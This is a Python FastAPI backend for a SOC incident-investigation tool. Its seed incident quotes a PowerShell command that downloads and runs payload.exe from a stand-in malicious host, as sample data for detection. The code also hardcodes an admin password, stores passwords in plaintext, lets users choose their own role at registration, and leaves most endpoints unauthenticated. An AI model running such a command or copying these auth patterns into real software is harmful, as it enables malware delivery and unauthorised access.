"""
SOC Copilot - FastAPI Main Application
Full REST API backend replacing the Express server.
"""
import os, sys, uuid, asyncio
from datetime import datetime
from typing import Dict, Any, List, Optional
from fastapi import Depends, HTTPException, status
from fastapi.responses import HTMLResponse
from pydantic import BaseModel, Field

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from backend_python.app_factory import create_app
from backend_python.config import config
from backend_python.logger import logger
from backend_python.auth import create_access_token, get_current_user
from backend_python.log_parser import parse_and_normalize_logs
from backend_python.ioc_extractor import extract_iocs
from backend_python.attack_detection import run_attack_detection_and_mitre
from backend_python.threat_intel import orchestrate_threat_enrichment
from backend_python.risk_scoring import calculate_risk_score, get_severity_max
from backend_python.ai_engine import query_ai_engine
from backend_python.graph_generator import generate_relationship_graph
from backend_python.report_generator import generate_html_report

app = create_app()

# In-Memory Stores
incidents_store: Dict[str, Dict[str, Any]] = {}
users_store: Dict[str, Dict[str, Any]] = {
    "admin": {"username": "admin", "email": "admin@soc-copilot.security", "password": "adminpassword", "role": "Lead Security Analyst", "joinedAt": datetime.utcnow().isoformat()}
}
logs_store: Dict[str, List[Dict[str, Any]]] = {}
chat_store: Dict[str, List[Dict[str, Any]]] = {}

# Pydantic Schemas
class LogPayload(BaseModel):
    title: str
    raw_logs: str

class LoginPayload(BaseModel):
    username: str
    password: str

class RegisterPayload(BaseModel):
    username: str
    email: str
    password: str
    role: Optional[str] = "SOC Analyst Tier 1"

class ApprovalPayload(BaseModel):
    action: str
    approved: bool
    analyst: str

class StepPayload(BaseModel):
    next_node: Optional[str] = None

class ChatPayload(BaseModel):
    message: str

def create_empty_incident(inc_id: str, title: str, raw_logs: str) -> Dict[str, Any]:
    return {
        "id": inc_id, "title": title, "description": "Advanced cognitive security incident investigation.",
        "rawLogs": raw_logs, "status": "new", "currentAgent": "Supervisor", "logsAnalyzed": 1,
        "riskScore": 30, "confidenceScore": 85, "iocs": [], "mitreMappings": [], "hypotheses": [],
        "timeline": [], "approvalsRequired": [], "approvalsGranted": {}, "triageDetails": None,
        "attackStory": [], "predictions": [], "detectionRules": [],
        "auditTrail": [{"timestamp": datetime.utcnow().isoformat() + "Z", "agent": "System", "action": "INITIALIZE", "details": f"Incident record {inc_id} initialized."}],
    }

# Seed Incident
SEED_ID = "INC-2026-8841"
SEED_RAW = '2026-07-19T08:30:12Z Sysmon EventID=1 (ProcessCreate) Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" CommandLine="powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command (New-Object System.Net.WebClient).DownloadFile(\'http://malicious-domain.com/payload.exe\', \'C:\\Users\\Public\\payload.exe\'); Start-Process \'C:\\Users\\Public\\payload.exe\'" 2026-07-19T08:30:45Z Sysmon EventID=11 (FileCreate) TargetFilename="C:\\Users\\Public\\payload.exe" 2026-07-19T08:31:05Z Security EventID=4625 TargetUserName="administrator" WorkstationName="DC-01" SubStatus="0xC000006A" ipAddress="185.220.101.5"'

seed_inc = create_empty_incident(SEED_ID, "Ransomware Delivery & Brute Force on DC-01", SEED_RAW)
seed_inc["status"] = "investigating"
seed_inc["currentAgent"] = "Investigation Agent"
seed_inc["riskScore"] = 95
seed_inc["triageDetails"] = {"severity": "CRITICAL", "deduplicated": True, "isFalsePositive": False, "businessImpact": "Active infection threat on domain infrastructure.", "assetCriticality": "Critical", "reasoning": "PowerShell download coupled with Tor IP failed logins."}
seed_inc["iocs"] = [
    {"type": "Domain", "value": "malicious-domain.com", "source": "VirusTotal v3", "reputation": "malicious", "findings": "C2 Server hostname."},
    {"type": "URL", "value": "http://malicious-domain.com/payload.exe", "source": "VirusTotal", "reputation": "malicious", "findings": "Dropper executable."},
    {"type": "IP", "value": "185.220.101.5", "source": "AbuseIPDB", "reputation": "malicious", "findings": "Tor Exit Node."},
]
seed_inc["timeline"] = [
    {"timestamp": "2026-07-19T08:30:12Z", "event": "Outbound PowerShell", "severity": "HIGH", "source": "Sysmon 1", "details": "powershell.exe requested payload."},
    {"timestamp": "2026-07-19T08:30:45Z", "event": "Binary Written", "severity": "CRITICAL", "source": "Sysmon 11", "details": "Payload written to disk."},
    {"timestamp": "2026-07-19T08:31:05Z", "event": "Failed Logon", "severity": "HIGH", "source": "Security 4625", "details": "Failed logon from Tor exit node."},
]
seed_inc["mitreMappings"] = [
    {"tactic": "Execution", "technique": "T1059.001 - PowerShell", "evidence": "Sysmon powershell.exe execution.", "confidence": 95},
    {"tactic": "C2", "technique": "T1105 - Ingress Tool Transfer", "evidence": "Outbound download.", "confidence": 90},
]
incidents_store[SEED_ID] = seed_inc
logs_store[SEED_ID] = parse_and_normalize_logs(SEED_RAW)
chat_store[SEED_ID] = [{"role": "assistant", "content": "Welcome! Loaded logs from INC-2026-8841."}]

# ===================================================================
# AUTH ENDPOINTS
# ===================================================================
@app.post("/api/auth/register", status_code=201)
async def register(payload: RegisterPayload):
    if payload.username in users_store:
        raise HTTPException(400, detail="Username already exists.")
    users_store[payload.username] = {"username": payload.username, "email": payload.email, "password": payload.password, "role": payload.role or "SOC Analyst", "joinedAt": datetime.utcnow().isoformat()}
    token = create_access_token(payload.username, payload.role or "SOC Analyst")
    return {"user": {"username": payload.username, "email": payload.email, "role": payload.role}, "token": token}

@app.post("/api/auth/login")
async def login(payload: LoginPayload):
    user = users_store.get(payload.username)
    if not user or user["password"] != payload.password:
        raise HTTPException(401, detail="Invalid credentials.")
    token = create_access_token(payload.username, user["role"])
    return {"user": {"username": user["username"], "email": user["email"], "role": user["role"]}, "token": token}

@app.get("/api/auth/profile")
async def profile(user: dict = Depends(get_current_user)):
    found = users_store.get(user["username"])
    if not found:
        raise HTTPException(404, detail="User not found")
    return {"username": found["username"], "email": found["email"], "role": found["role"], "joinedAt": found["joinedAt"]}

# ===================================================================
# HEALTH
# ===================================================================
@app.get("/api/health")
async def health():
    return {"status": "ok", "timestamp": datetime.utcnow().isoformat() + "Z", "environment": config.NODE_ENV, "api_version": "1.0.0", "gemini_connected": bool(config.GEMINI_API_KEY), "grok_connected": bool(config.GROK_API_KEY)}

# ===================================================================
# INCIDENTS
# ===================================================================
@app.get("/api/incidents")
async def list_incidents():
    return list(incidents_store.values())

@app.get("/api/incidents/{inc_id}")
async def get_incident(inc_id: str):
    inc = incidents_store.get(inc_id)
    if not inc:
        raise HTTPException(404, detail="Incident not found")
    return inc

@app.get("/api/incidents/{inc_id}/logs")
async def get_incident_logs(inc_id: str):
    return logs_store.get(inc_id, [])

@app.post("/api/incidents", status_code=201)
async def create_incident(payload: LogPayload):
    inc_id = f"INC-{datetime.utcnow().year}-{uuid.uuid4().hex[:4].upper()}"
    incident = create_empty_incident(inc_id, payload.title, payload.raw_logs)

    # Parse logs
    parsed = parse_and_normalize_logs(payload.raw_logs)
    logs_store[inc_id] = parsed
    incident["logsAnalyzed"] = len(parsed)

    # Extract IOCs
    extracted = extract_iocs(payload.raw_logs)
    enriched = await orchestrate_threat_enrichment(extracted)
    incident["iocs"] = enriched

    # Detect attacks and get MITRE mappings
    alerts, mappings = run_attack_detection_and_mitre(parsed)
    incident["mitreMappings"] = mappings

    # Calculate risk score
    max_sev = get_severity_max(alerts)
    incident["riskScore"] = calculate_risk_score(max_sev, enriched, len(alerts))
    incident["triageDetails"] = {
        "severity": max_sev, "deduplicated": True, "isFalsePositive": False,
        "businessImpact": f"Analysis identified {len(alerts)} attack indicators.",
        "assetCriticality": "Medium", "reasoning": f"Extracted {len(enriched)} IOCs.",
    }

    # Timeline from parsed logs
    incident["timeline"] = [
        {"timestamp": l["timestamp"], "event": l["eventType"], "severity": l["severity"], "source": l["processName"] or "Log Engine", "details": l["raw"][:120]}
        for l in parsed if l["severity"] in ("HIGH", "CRITICAL", "MEDIUM")
    ][:10]

    # Initialize chat
    chat_store[inc_id] = [{"role": "assistant", "content": f"Parsed logs for {inc_id}. Identified {len(alerts)} alerts with risk score {incident['riskScore']}/100."}]
    incidents_store[inc_id] = incident
    logger.info("API", f"Created incident {inc_id}")
    return incident

@app.post("/api/incidents/{inc_id}/step")
async def execute_step(inc_id: str, payload: StepPayload):
    """Execute next multi-agent step (simplified - runs analysis pipeline)."""
    incident = incidents_store.get(inc_id)
    if not incident:
        raise HTTPException(404, detail="Incident not found")

    # Simplified pipeline: run through remaining agents
    next_node = payload.next_node or incident.get("currentAgent", "Supervisor")
    agent_order = ["Supervisor", "Triage", "IOC_Enrichment", "MITRE_Mapper", "Investigation_Agent", "Attack_Story_Generator", "Threat_Prediction", "Purple_Team", "Reporting"]
    status_order = ["new", "triaging", "enriching", "investigating", "investigating", "generating_report", "generating_report", "generating_report", "completed"]

    current_idx = 0
    for i, agent in enumerate(agent_order):
        if agent == next_node:
            current_idx = i
            break

    if current_idx < len(agent_order) - 1:
        incident["currentAgent"] = agent_order[current_idx + 1]
        incident["status"] = status_order[current_idx + 1]
    else:
        incident["status"] = "completed"
        incident["currentAgent"] = "Completed"

    incident["auditTrail"].append({"timestamp": datetime.utcnow().isoformat() + "Z", "agent": next_node, "action": "STEP_COMPLETED", "details": f"Executed step: {next_node}"})
    incidents_store[inc_id] = incident
    return incident

@app.post("/api/incidents/{inc_id}/approve")
async def approve_action(inc_id: str, payload: ApprovalPayload):
    incident = incidents_store.get(inc_id)
    if not incident:
        raise HTTPException(404, detail="Incident not found")
    incident.setdefault("approvalsGranted", {})[payload.action] = {"approved": payload.approved, "analyst": payload.analyst, "timestamp": datetime.utcnow().isoformat() + "Z"}
    incident["auditTrail"].append({"timestamp": datetime.utcnow().isoformat() + "Z", "agent": "Human Analyst", "action": "APPROVE" if payload.approved else "REJECT", "details": f"Analyst {payload.analyst} {'approved' if payload.approved else 'rejected'} {payload.action}."})
    return incident

# ===================================================================
# CHAT
# ===================================================================
@app.post("/api/incidents/{inc_id}/chat")
async def chat_message(inc_id: str, payload: ChatPayload):
    incident = incidents_store.get(inc_id)
    if not incident:
        raise HTTPException(404, detail="Incident not found")
    history = chat_store.get(inc_id, [])
    history.append({"role": "user", "content": payload.message})

    context = f"Incident: {incident['title']}\nRisk: {incident['riskScore']}/100\nIOCs: {incident['iocs']}\nTimeline: {incident['timeline']}"
    prompt = f"{context}\n\nAnalyst: {payload.message}"
    reply = await query_ai_engine(prompt, "You are a Tier-3 SOC analyst. Answer technically.")
    history.append({"role": "assistant", "content": reply or "Analysis complete."})
    chat_store[inc_id] = history
    return {"history": history}

@app.get("/api/incidents/{inc_id}/chat")
async def get_chat_history(inc_id: str):
    return chat_store.get(inc_id, [])

# ===================================================================
# RELATIONSHIP GRAPH
# ===================================================================
@app.get("/api/incidents/{inc_id}/relationship-graph")
async def relationship_graph(inc_id: str):
    incident = incidents_store.get(inc_id)
    if not incident:
        raise HTTPException(404, detail="Incident not found")
    logs = logs_store.get(inc_id, [])
    graph = generate_relationship_graph(inc_id, incident["title"], incident.get("iocs", []), logs)
    return graph

# ===================================================================
# REPORTS
# ===================================================================
@app.get("/api/reports/{inc_id}/download")
async def download_report(inc_id: str):
    incident = incidents_store.get(inc_id)
    if not incident:
        raise HTTPException(404, detail="Incident not found")
    html = generate_html_report(incident)
    return HTMLResponse(content=html, headers={"Content-Disposition": f"attachment; filename=soc_report_{inc_id}.html"})

# ===================================================================
# MAIN ENTRY
# ===================================================================
if __name__ == "__main__":
    import uvicorn
    logger.info("MAIN", f"Starting SOC Copilot FastAPI on {config.HOST}:{config.PORT}")
    uvicorn.run("backend_python.main:app", host=config.HOST, port=config.PORT, reload=True)
